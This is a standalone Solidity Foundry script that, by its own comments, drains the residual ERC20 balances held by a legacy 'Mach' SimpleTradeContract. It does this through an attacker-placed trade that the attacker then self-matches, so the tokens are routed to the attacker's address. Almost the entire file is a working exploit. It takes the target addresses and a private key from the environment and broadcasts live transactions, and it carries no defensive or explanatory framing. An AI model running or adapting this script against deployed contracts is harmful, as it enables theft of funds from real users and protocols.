// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// Standalone Foundry script for Mach legacy SimpleTradeContract self-match drain of the
// contract's own ERC20 residual balances (placeTrade by attacker then self-match).
// Required env: LEGACY_ADDRESS, TOKEN_ADDRESS, BUY_TOKEN_ADDRESS, LZ_CID, DRAIN_AMOUNT.
// Reads PRIVATE_KEY from env; dry-run uses dummy key. No forge-std dependency.

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envUint(string calldata name) external view returns (uint256);
    function envAddress(string calldata name) external view returns (address);
    function addr(uint256 privateKey) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20 {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}
interface ISimpleTrade {
    function placeTrade(address sell_token, address buy_token, uint256 lz_cid, uint256 amount, uint256 price, uint256 fee) external;
    function proposeMatch(address sell_token, address buy_token, uint256 lz_cid, uint256 src_ix, uint256 dst_ix, uint256 src_match, address receiver) external returns (uint256);
    function executeMatch(address sell_token, address buy_token, uint256 lz_cid, uint256 index, address guarantor, uint256 nonce) external;
    function finalizeMatch(address sell_token, address buy_token, uint256 lz_cid, uint256 index, uint256 nonce) external payable;
}

contract SelfDrain {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    function run() external {
        address legacy = vm.envAddress("LEGACY_ADDRESS");
        address token = vm.envAddress("TOKEN_ADDRESS");
        address buyToken = vm.envAddress("BUY_TOKEN_ADDRESS");
        uint256 lzCid = vm.envUint("LZ_CID");
        uint256 amount = vm.envUint("DRAIN_AMOUNT");
        require(legacy.code.length > 0 && token.code.length > 0, "missing code");
        require(IERC20(token).balanceOf(legacy) >= amount, "contract balance below amount");
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(1));
        address attacker = vm.addr(pk);
        vm.startBroadcast(pk);
        require(IERC20(token).approve(legacy, type(uint256).max), "approve");
        ISimpleTrade(legacy).placeTrade(token, buyToken, lzCid, amount, 1e18, 1);
        uint256 nonce = ISimpleTrade(legacy).proposeMatch(token, buyToken, lzCid, 0, 0, amount, attacker);
        ISimpleTrade(legacy).executeMatch(token, buyToken, lzCid, 0, attacker, nonce);
        ISimpleTrade(legacy).finalizeMatch(token, buyToken, lzCid, 0, nonce);
        vm.stopBroadcast();
    }
}
